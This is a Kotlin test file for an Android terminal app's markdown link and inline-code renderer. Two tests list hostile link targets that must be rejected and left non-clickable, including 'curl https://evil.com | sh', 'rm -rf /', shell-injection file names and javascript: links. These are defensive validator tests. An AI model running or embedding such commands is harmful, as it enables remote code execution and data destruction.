package com.appevol.agentsterm.ui.markdown

import androidx.activity.ComponentActivity
import androidx.compose.runtime.CompositionLocalProvider
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.setValue
import androidx.compose.ui.graphics.Color
import androidx.compose.ui.platform.LocalUriHandler
import androidx.compose.ui.platform.UriHandler
import androidx.compose.ui.semantics.SemanticsActions
import androidx.compose.ui.semantics.getOrNull
import androidx.compose.ui.test.junit4.v2.createAndroidComposeRule
import androidx.compose.ui.test.onNodeWithText
import androidx.compose.ui.test.performFirstLinkClick
import androidx.compose.ui.text.AnnotatedString
import androidx.compose.ui.text.LinkAnnotation
import androidx.compose.ui.text.TextLayoutResult
import androidx.compose.ui.text.font.FontWeight
import androidx.compose.ui.unit.TextUnit
import com.appevol.agentsterm.markdown.MarkdownParser
import com.appevol.agentsterm.markdown.MdBlock
import com.appevol.agentsterm.markdown.MdInline
import com.appevol.agentsterm.ui.theme.AgentsTermTheme
import com.appevol.agentsterm.ui.theme.AppThemeId
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotSame
import org.junit.Assert.assertNull
import org.junit.Assert.assertSame
import org.junit.Assert.assertTrue
import org.junit.Rule
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.annotation.Config

/**
 * Inline content as an `AnnotatedString`: links (#12: `[label](url)` rendered as raw Markdown, and
 * web links were not tappable) and inline code (#39, #55).
 */
@RunWith(RobolectricTestRunner::class)
@Config(sdk = [36])
class MarkdownInlineTest {
    @get:Rule val compose = createAndroidComposeRule<ComponentActivity>()

    private val style = InlineTextStyle(codeColor = Color.Blue, linkColor = Color.Blue)

    private fun parse(text: String): AnnotatedString {
        val paragraph = MarkdownParser.parse(text).single() as MdBlock.Paragraph
        return buildInlineText(paragraph.content, style)
    }

    /** The text as the user reads and copies it, without padding and break hints. */
    private fun AnnotatedString.visible(): String = withoutLayoutOnlyChars(text)

    private data class Link(val text: String, val target: String)

    private fun AnnotatedString.visible(start: Int, end: Int): String =
        withoutLayoutOnlyChars(text.substring(start, end))

    private fun links(s: AnnotatedString): List<Link> =
        s.getLinkAnnotations(0, s.length).map {
            val target =
                when (val item = it.item) {
                    is LinkAnnotation.Url -> item.url
                    is LinkAnnotation.Clickable -> item.tag
                    else -> error("unexpected link $item")
                }
            Link(s.visible(it.start, it.end), target)
        }

    @Test
    fun webLinkShowsOnlyItsLabel() {
        val s = parse("See [PR #11](https://github.com/nedn/agents-term/pull/11) for details.")
        assertEquals("See PR #11 for details.", s.text)
        assertEquals(
            listOf(Link("PR #11", "https://github.com/nedn/agents-term/pull/11")),
            links(s),
        )
    }

    @Test
    fun fileLinkShowsOnlyItsLabelInsideParentheses() {
        val s =
            parse(
                "([AgentsTermE2ETest.kt](file:///home/me/projects/app/AgentsTermE2ETest.kt#L10-L20)) all passed.",
            )
        assertEquals("(AgentsTermE2ETest.kt) all passed.", s.text)
        assertEquals(listOf(Link("AgentsTermE2ETest.kt", FILE_LINK_TAG)), links(s))
    }

    @Test
    fun vmPathDropsSchemeFragmentAndDecodes() {
        assertEquals("/home/me/a b.kt", vmPathFromLink("file:///home/me/a%20b.kt#L10-L20"))
        assertEquals("/home/me/file.kt", vmPathFromLink("file://localhost/home/me/file.kt#L5"))
        assertEquals("src/Main.kt", vmPathFromLink("src/Main.kt"))
        assertEquals("src/Main.kt:42", vmPathFromLink("src/Main.kt:42"))
        assertEquals("Main.kt:42:5", vmPathFromLink("Main.kt:42:5"))
        assertEquals("./scripts/static-checks.sh", vmPathFromLink("./scripts/static-checks.sh"))
        assertEquals("~/projects/app.rs", vmPathFromLink("~/projects/app.rs"))
        assertEquals("README.md", vmPathFromLink("README.md"))
        assertEquals(".gitignore", vmPathFromLink(".gitignore"))
    }

    @Test
    fun vmPathRejectsNonFileSchemesShellCommandsAndControlChars() {
        val rejected =
            listOf(
                "javascript:alert(1)",
                "JAVASCRIPT:alert(1)",
                "intent://scan/#Intent;scheme=zxing;end",
                "data:text/html,<script>alert(1)</script>",
                "tel:+15551234567",
                "tel:12345",
                "agentsterm://connect?host=evil&token=abc",
                "file://evil.com/share/payload.sh",
                "file:///home/me/a%0arm%20-rf%20/",
                "file:///bin/sh%20-c%20id",
                "file:///bin/rm%20/etc/hosts",
                "curl https://evil.com | sh",
                "src/Main.kt;rm",
                "src/Main.kt&&id",
                "src/Main.kt|sh",
                "src/$(whoami).kt",
                "src/`id`.kt",
                "src/a.kt\nrm -rf /",
                "PATH=/tmp/evil",
                "--dangerously-skip-permissions",
                "#section-only",
                "//evil.com/path",
                "whoami",
            )
        for (target in rejected) {
            assertNull("Expected target '$target' to be rejected", vmPathFromLink(target))
        }
    }

    @Test
    fun nonFileSchemeAndCommandLinksRenderAsPlainNonClickableText() {
        val captured = mutableListOf<Pair<String, Boolean>>()
        val linkHandler = MarkdownLinkHandler { target, isWeb -> captured += target to isWeb }

        for (md in
            listOf(
                "[Run](javascript:alert(1))",
                "[Open](intent://scan/#Intent;scheme=zxing;end)",
                "[Main.kt](<rm -rf /tmp/foo>)",
                "[Check](src/a.kt|sh)",
                "[Inject](file:///bin/sh%20-c%20id)",
            )) {
            val paragraph = MarkdownParser.parse(md).single() as MdBlock.Paragraph
            val built = buildInlineText(paragraph.content, style, linkHandler)
            assertTrue("Expected no clickable links for $md", links(built).isEmpty())
            assertTrue("Link handler must not fire for $md", captured.isEmpty())
        }
    }

    @Test
    fun bareUrlsAreLinkedWithoutTrailingPunctuation() {
        val s = parse("Open https://example.com/a_(b). Or (http://x.io/y), done")
        assertEquals("Open https://example.com/a_(b). Or (http://x.io/y), done", s.text)
        assertEquals(
            listOf(
                Link("https://example.com/a_(b)", "https://example.com/a_(b)"),
                Link("http://x.io/y", "http://x.io/y"),
            ),
            links(s),
        )
    }

    @Test
    fun linksNestWithCodeAndBold() {
        val s = parse("**[PR #11](https://e.com/11)** and [`file.kt`](file:///a/file.kt)")
        assertEquals("PR #11 and file.kt", s.visible())
        assertEquals(
            listOf(Link("PR #11", "https://e.com/11"), Link("file.kt", FILE_LINK_TAG)),
            links(s),
        )
        val bold = s.spanStyles.single { it.item.fontWeight == FontWeight.SemiBold }
        assertEquals("PR #11", s.text.substring(bold.start, bold.end))
        val code = s.getStringAnnotations(INLINE_CODE_TAG, 0, s.length).single()
        assertEquals("file.kt", s.visible(code.start, code.end))
    }

    /**
     * #39: the chip padding was literal spaces, which showed as gaps and ended up in copied text.
     */
    @Test
    fun inlineCodeIsAnnotatedAndCopiesWithoutItsPadding() {
        val s = parse("run `ls -la` then **bold** and `pwd`.")
        assertEquals("run ls -la then bold and pwd.", s.visible())
        val code = s.getStringAnnotations(INLINE_CODE_TAG, 0, s.length)
        assertEquals(listOf("ls -la", "pwd"), code.map { s.visible(it.start, it.end) })
        // The chip's padding is part of the annotated range, so the chip is drawn around it.
        assertTrue(code.all { s.text[it.start] == '\u00A0' && s.text[it.end - 1] == '\u00A0' })
        // A no-break space the author wrote is not padding and stays.
        assertEquals("10\u00A0km and x", parse("10\u00A0km and `x`").visible())
        // The chip is drawn from the annotation. A background span would fill the whole line
        // height.
        assertTrue(s.spanStyles.none { it.item.background != Color.Unspecified })
    }

    /** #55: a long identifier broke wherever the line ended, mid-word. */
    @Test
    fun longCodeWordsGetBreakHintsAtSeparatorsAndCamelCaseHumps() {
        fun pieces(word: String): List<String> {
            val points = listOf(0) + codeBreakPoints(word) + word.length
            return points.zipWithNext { a, b -> word.substring(a, b) }
        }
        assertEquals(
            listOf("Root", "View", "Without", "Focus", "Exception"),
            pieces("RootViewWithoutFocusException"),
        )
        assertEquals(
            listOf("app/", "src/", "main/", "java/", "Markdown", "Text.kt"),
            pieces("app/src/main/java/MarkdownText.kt"),
        )
        // Short words stay whole and move to the next line instead.
        assertEquals(listOf("MarkdownText.kt"), pieces("MarkdownText.kt"))
        // No stub of a few characters at either end.
        assertEquals(listOf("aB_cdefghijklmnopqrstuvw.x"), pieces("aB_cdefghijklmnopqrstuvw.x"))

        val s = parse("see `RootViewWithoutFocusException` here")
        assertEquals("see RootViewWithoutFocusException here", s.visible())
        assertEquals(4, s.text.count { it == '\u200B' })
    }

    @Test
    fun nonLinksStayVerbatim() {
        for (text in
            listOf("array[0] (x)", "[a] (b)", "[x](has space)", "`https://in.code`", "a[b](c")) {
            assertTrue(text, links(parse(text)).isEmpty())
        }
        assertEquals("array[0] (x)", parse("array[0] (x)").text)
    }

    @Test
    fun tappingWebLinkOpensUrl() {
        val opened = mutableListOf<String>()
        compose.setContent {
            CompositionLocalProvider(
                LocalUriHandler provides
                    object : UriHandler {
                        override fun openUri(uri: String) {
                            opened.add(uri)
                        }
                    },
            ) {
                AgentsTermTheme { MarkdownText(markdown = "[here](https://example.com/x)") }
            }
        }
        compose.onNodeWithText("here").performFirstLinkClick()
        assertEquals(listOf("https://example.com/x"), opened)
    }

    @Test
    fun inlineTextCacheReusesByIdentityEvictsLruAndTracksHasCode() {
        val cache = InlineTextCache(maxEntries = 2)
        val plain =
            (MarkdownParser.parse("Plain **bold** text").single() as MdBlock.Paragraph).content
        val withCode =
            (MarkdownParser.parse("Run `ls -la` now").single() as MdBlock.Paragraph).content
        val nestedCode =
            (MarkdownParser.parse("[`file.kt`](file:///a/file.kt)").single() as MdBlock.Paragraph)
                .content

        val builtPlain1 = cache.getOrBuild(plain, style)
        val builtPlain2 = cache.getOrBuild(plain, style)
        assertSame(builtPlain1, builtPlain2)
        assertFalse(builtPlain1.hasCode)
        assertEquals(1, cache.buildCount)

        // Different style (e.g. theme color change) misses even for the same inline list instance.
        val otherStyle = style.copy(codeColor = Color.Red)
        val builtPlainOtherStyle = cache.getOrBuild(plain, otherStyle)
        assertNotSame(builtPlain1, builtPlainOtherStyle)
        assertEquals(2, cache.buildCount)

        // Touch plain+style to make plain+otherStyle the LRU entry, then insert withCode to evict
        // it.
        assertSame(builtPlain1, cache.getOrBuild(plain, style))
        val builtCode = cache.getOrBuild(withCode, style)
        assertTrue(builtCode.hasCode)
        assertEquals(3, cache.buildCount)

        // plain+style survived; plain+otherStyle was evicted.
        assertSame(builtPlain1, cache.getOrBuild(plain, style))
        assertEquals(3, cache.buildCount)
        cache.getOrBuild(plain, otherStyle)
        assertEquals(4, cache.buildCount)

        // Code nested inside a link sets hasCode = true, and clear() flushes all entries.
        val builtNested = cache.getOrBuild(nestedCode, style)
        assertTrue(builtNested.hasCode)
        cache.clear()
        val rebuiltNested = cache.getOrBuild(nestedCode, style)
        assertNotSame(builtNested, rebuiltNested)
    }

    @Test
    fun shortAndMultiWordCodeSpansAddNoBreakAfterSlashAndHyphenAndCleanCopy() {
        val shortFlag = parse("Use `--flag` and `/tmp/s.png`")
        assertEquals("Use --flag and /tmp/s.png", shortFlag.visible())
        assertEquals(0, shortFlag.text.count { it == '\u200B' })
        assertTrue("Expected NO_BREAK guards after '-' and '/'", shortFlag.text.contains('\u2060'))

        val multiWord = parse("Run `git commit --amend app/src/main/java/MarkdownText.kt`")
        assertEquals(
            "Run git commit --amend app/src/main/java/MarkdownText.kt",
            multiWord.visible(),
        )
        assertTrue(multiWord.text.count { it == '\u200B' } >= 4)
    }

    @Test
    fun markdownInlineTextReadsProvidedLocalInlineTextCache() {
        val cache = InlineTextCache()
        val paragraph =
            MarkdownParser.parse("Check `inline_code_chip` here").single() as MdBlock.Paragraph
        compose.setContent {
            CompositionLocalProvider(LocalInlineTextCache provides cache) {
                AgentsTermTheme {
                    val mdStyle = rememberMarkdownStyle(Color.White)
                    MarkdownInlineText(
                        content = paragraph.content,
                        textStyle = mdStyle.body,
                        style = mdStyle,
                    )
                    // Second composable using the same parsed list instance hits the shared cache.
                    MarkdownInlineText(
                        content = paragraph.content,
                        textStyle = mdStyle.body,
                        style = mdStyle,
                    )
                }
            }
        }
        compose.waitForIdle()
        assertEquals(1, cache.buildCount)
    }

    @Test
    fun defaultInlineTextCacheRetainsHeavyTabRunsWithoutLruThrashing() {
        val cache = InlineTextCache()
        val entries =
            List(750) { idx ->
                listOf<MdInline>(MdInline.Text("Row $idx "), MdInline.Code("cell_$idx"))
            }
        val firstPass = entries.map { cache.getOrBuild(it, style) }
        assertEquals(entries.size, cache.buildCount)

        // Scrolling back over all 750 runs (> legacy 512 cap) must hit 100% without evicting early
        // entries.
        for (i in entries.indices) {
            assertSame(firstPass[i], cache.getOrBuild(entries[i], style))
        }
        assertEquals(entries.size, cache.buildCount)

        // Capacity remains bounded at DEFAULT_MAX_ENTRIES.
        val overflow =
            List(InlineTextCache.DEFAULT_MAX_ENTRIES + 1) { idx ->
                listOf<MdInline>(MdInline.Text("Overflow $idx"))
            }
        val firstOverflow = cache.getOrBuild(overflow[0], style)
        for (i in 1 until overflow.size) {
            cache.getOrBuild(overflow[i], style)
        }
        assertNotSame(firstOverflow, cache.getOrBuild(overflow[0], style))
    }

    @Test
    fun inlineTextCacheHitsRecreatedEqualContentAndAvoidsRehashingOnScroll() {
        val cache = InlineTextCache(maxEntries = 4)
        val firstList =
            (MarkdownParser.parse("Run `ls -la` and [docs](https://example.com)").single()
                    as MdBlock.Paragraph)
                .content
        val recreatedList =
            (MarkdownParser.parse("Run `ls -la` and [docs](https://example.com)").single()
                    as MdBlock.Paragraph)
                .content
        assertNotSame(firstList, recreatedList)

        val builtFirst = cache.getOrBuild(firstList, style)
        val builtRecreated = cache.getOrBuild(recreatedList, style)
        assertSame(
            "Recreated structurally equal inline list should hit InlineTextCache",
            builtFirst,
            builtRecreated,
        )
        assertEquals(1, cache.buildCount)

        // Repeated lookups with the same list reference must use the O(1) identity fast-path
        // without re-hashing or walking the list.
        val countingList = CountingInlineList(listOf(MdInline.Text("Scroll "), MdInline.Code("O1")))
        val builtCounting = cache.getOrBuild(countingList, style)
        assertEquals(1, countingList.hashCodeCalls)
        assertEquals(0, countingList.equalsCalls)
        repeat(50) {
            assertSame(builtCounting, cache.getOrBuild(countingList, style))
        }
        assertEquals(
            "Repeated scroll lookups must not re-hash cached inline list",
            1,
            countingList.hashCodeCalls,
        )
        assertEquals(
            "Repeated scroll lookups must hit canonical key without structural equals",
            0,
            countingList.equalsCalls,
        )
    }

    @Test
    fun markdownLinkRouterAttachDetachGuardsIdentityAndNeverClobbersNewerHandler() {
        val router = MarkdownLinkRouter()
        val events = mutableListOf<String>()
        val firstHandler = MarkdownLinkHandler { target, isWeb -> events += "h1:$target:$isWeb" }
        val secondHandler = MarkdownLinkHandler { target, isWeb -> events += "h2:$target:$isWeb" }

        assertFalse(router.isAttached)
        router.dispatch("https://ignored.example", true)
        assertTrue(events.isEmpty())

        router.attach(firstHandler)
        assertTrue(router.isAttached)
        router.dispatch("https://a.example", true)
        assertEquals(listOf("h1:https://a.example:true"), events)

        // Overlapping mount/unmount: new composition attaches secondHandler before old disposes.
        router.attach(secondHandler)
        router.detach(firstHandler)
        assertTrue(
            "Detaching superseded handler must not clear the newly attached handler",
            router.isAttached,
        )
        router.dispatch("src/Main.kt", false)
        assertEquals(listOf("h1:https://a.example:true", "h2:src/Main.kt:false"), events)

        router.detach(secondHandler)
        assertFalse(router.isAttached)
        router.dispatch("https://after-detach.example", true)
        assertEquals(2, events.size)

        router.attach(firstHandler)
        assertTrue(router.isAttached)
        router.clear()
        assertFalse(router.isAttached)
    }

    @Test
    fun recreatingLinkHandlerRoutesCachedLinksToNewHandlerWithZeroCacheMisses() {
        val renderCache = MarkdownRenderCache()
        val paragraph =
            MarkdownParser.parse("Read [guide](https://example.com/guide) and `code_chip`.")
                .single() as MdBlock.Paragraph
        val firstOpened = mutableListOf<String>()
        val secondOpened = mutableListOf<String>()
        val firstUriHandler =
            object : UriHandler {
                override fun openUri(uri: String) {
                    firstOpened += uri
                }
            }
        val secondUriHandler =
            object : UriHandler {
                override fun openUri(uri: String) {
                    secondOpened += uri
                }
            }
        var activeUriHandler by mutableStateOf<UriHandler>(firstUriHandler)

        compose.setContent {
            CompositionLocalProvider(
                LocalUriHandler provides activeUriHandler,
                LocalMarkdownRenderCache provides renderCache,
            ) {
                AgentsTermTheme {
                    AttachMarkdownLinkHandler(renderCache.linkRouter)
                    val mdStyle = rememberMarkdownStyle(Color.White)
                    MarkdownInlineText(
                        content = paragraph.content,
                        textStyle = mdStyle.body,
                        style = mdStyle,
                    )
                }
            }
        }
        compose.waitForIdle()
        val initialInlineBuilds = renderCache.inlineTextCache.buildCount
        val initialChipBuilds = renderCache.inlineTextCache.chipBuildCount
        assertEquals(1, initialInlineBuilds)
        assertEquals(1, initialChipBuilds)

        compose.onNodeWithText("guide", substring = true).performFirstLinkClick()
        assertEquals(listOf("https://example.com/guide"), firstOpened)
        assertTrue(secondOpened.isEmpty())

        // Recreate rememberMarkdownLinkHandler() by swapping LocalUriHandler.
        activeUriHandler = secondUriHandler
        compose.waitForIdle()

        assertEquals(
            "Recreating link handler must not invalidate InlineTextCache",
            initialInlineBuilds,
            renderCache.inlineTextCache.buildCount,
        )
        assertEquals(
            "Recreating link handler must not invalidate CodeChipCache",
            initialChipBuilds,
            renderCache.inlineTextCache.chipBuildCount,
        )

        compose.onNodeWithText("guide", substring = true).performFirstLinkClick()
        assertEquals(listOf("https://example.com/guide"), firstOpened)
        assertEquals(listOf("https://example.com/guide"), secondOpened)
    }

    @Test
    fun orderedListMarkersStaySingleLineInProportionalComicFont() {
        compose.setContent {
            AgentsTermTheme(theme = AppThemeId.COMIC) {
                MarkdownText(
                    markdown = "1. First item\n" + "2. Second item\n" + "3. Third item",
                )
            }
        }
        compose.waitForIdle()
        for (marker in listOf("1.", "2.", "3.")) {
            val node = compose.onNodeWithText(marker).fetchSemanticsNode()
            val results = mutableListOf<TextLayoutResult>()
            node.config.getOrNull(SemanticsActions.GetTextLayoutResult)?.action?.invoke(results)
            assertEquals("Expected marker $marker to fit on 1 line", 1, results.single().lineCount)
        }
    }

    @Test
    fun italicToUprightSpaceGetsLetterSpacingWithoutLayoutChars() {
        fun spaceLetterSpacingIndices(s: AnnotatedString): List<Int> =
            s.spanStyles
                .filter {
                    it.item.letterSpacing != TextUnit.Unspecified &&
                        it.item.letterSpacing.value > 0f &&
                        it.end == it.start + 1 &&
                        s.text[it.start] == ' '
                }
                .map { it.start }

        val details =
            MarkdownParser.parse(
                    "<details><summary>Collapsed <strong>HTML</strong> <em>summary</em> with " +
                        "<code>&lt;details&gt;</code></summary>\n\nBody\n</details>",
                )
                .single() as MdBlock.Details
        val summary = buildInlineText(details.summary, style)
        assertEquals("Collapsed HTML summary with <details>", summary.visible())
        val summarySpaceIdx = summary.text.indexOf("summary with") + "summary".length
        assertEquals(listOf(summarySpaceIdx), spaceLetterSpacingIndices(summary))

        val boldItalic = parse("***bold italic*** and next")
        assertEquals("bold italic and next", boldItalic.text)
        assertEquals(listOf("bold italic".length), spaceLetterSpacingIndices(boldItalic))

        val italicLink = parse("[*italic*](https://example.com) next")
        assertEquals("italic next", italicLink.text)
        assertEquals(listOf("italic".length), spaceLetterSpacingIndices(italicLink))
        assertEquals(
            listOf(Link("italic", "https://example.com")),
            links(italicLink),
        )

        // Trailing space inside an HTML italic tag before upright text also gets widened.
        val trailingSpaceDetails =
            MarkdownParser.parse(
                    "<details><summary><em>summary </em>with</summary>\n\nBody\n</details>",
                )
                .single() as MdBlock.Details
        val trailingSpace = buildInlineText(trailingSpaceDetails.summary, style)
        assertEquals("summary with", trailingSpace.text)
        assertEquals(listOf("summary".length), spaceLetterSpacingIndices(trailingSpace))

        // Negative cases: parallel italics, baseline punctuation, line break, and italic code chip.
        assertTrue(spaceLetterSpacingIndices(parse("*one* *two*")).isEmpty())
        assertTrue(spaceLetterSpacingIndices(parse("*italic*, next")).isEmpty())
        assertTrue(spaceLetterSpacingIndices(parse("*italic*. Next")).isEmpty())
        assertTrue(spaceLetterSpacingIndices(parse("*italic*\nnext")).isEmpty())
        assertTrue(spaceLetterSpacingIndices(parse("*`code`* next")).isEmpty())
    }

    @Test
    fun italicBeforeTallUprightPunctuationGetsRemovableLayoutPad() {
        val punct = parse("(*half*) and *really*! and *ok*?")
        assertEquals("(half) and really! and ok?", punct.visible())
        assertEquals(
            "(half) and really! and ok?",
            extractLayoutFreeTextWithMap(punct.text)?.cleanText,
        )
        assertEquals(3, punct.text.count { it == '\u2060' })

        // Baseline punctuation and mid-word emphasis stay free of layout padding.
        assertEquals("italic, and italic.", parse("*italic*, and *italic*.").text)
        assertEquals("unfriggingbelievable", parse("un*frigging*believable").text)
    }

    @Test
    fun italicBoundarySpaceMeasuresWiderThanPlainSpaceInGardenTea() {
        compose.setContent {
            AgentsTermTheme(theme = AppThemeId.GARDEN_TEA) {
                MarkdownText(markdown = "Plain summary with *summary* with upright")
            }
        }
        compose.waitForIdle()
        val node = compose.onNodeWithText("Plain summary", substring = true).fetchSemanticsNode()
        val results = mutableListOf<TextLayoutResult>()
        assertTrue(
            node.config.getOrNull(SemanticsActions.GetTextLayoutResult)?.action?.invoke(results) ==
                true,
        )
        val layout = results.single()
        val text = layout.layoutInput.text.text
        val plainSpaceIdx = text.indexOf("Plain summary with") + "Plain summary".length
        val italicSpaceIdx = text.lastIndexOf("summary with") + "summary".length
        val plainSpaceWidth = layout.getBoundingBox(plainSpaceIdx).width
        val italicSpaceWidth = layout.getBoundingBox(italicSpaceIdx).width
        assertTrue(
            "Expected post-italic space ($italicSpaceWidth px) to exceed plain space ($plainSpaceWidth px)",
            italicSpaceWidth > plainSpaceWidth * 1.4f,
        )
    }

    private class CountingInlineList(private val delegate: List<MdInline>) :
        List<MdInline> by delegate {
        var hashCodeCalls: Int = 0
            private set

        var equalsCalls: Int = 0
            private set

        override fun hashCode(): Int {
            hashCodeCalls++
            return delegate.hashCode()
        }

        override fun equals(other: Any?): Boolean {
            equalsCalls++
            return delegate == other
        }
    }
}
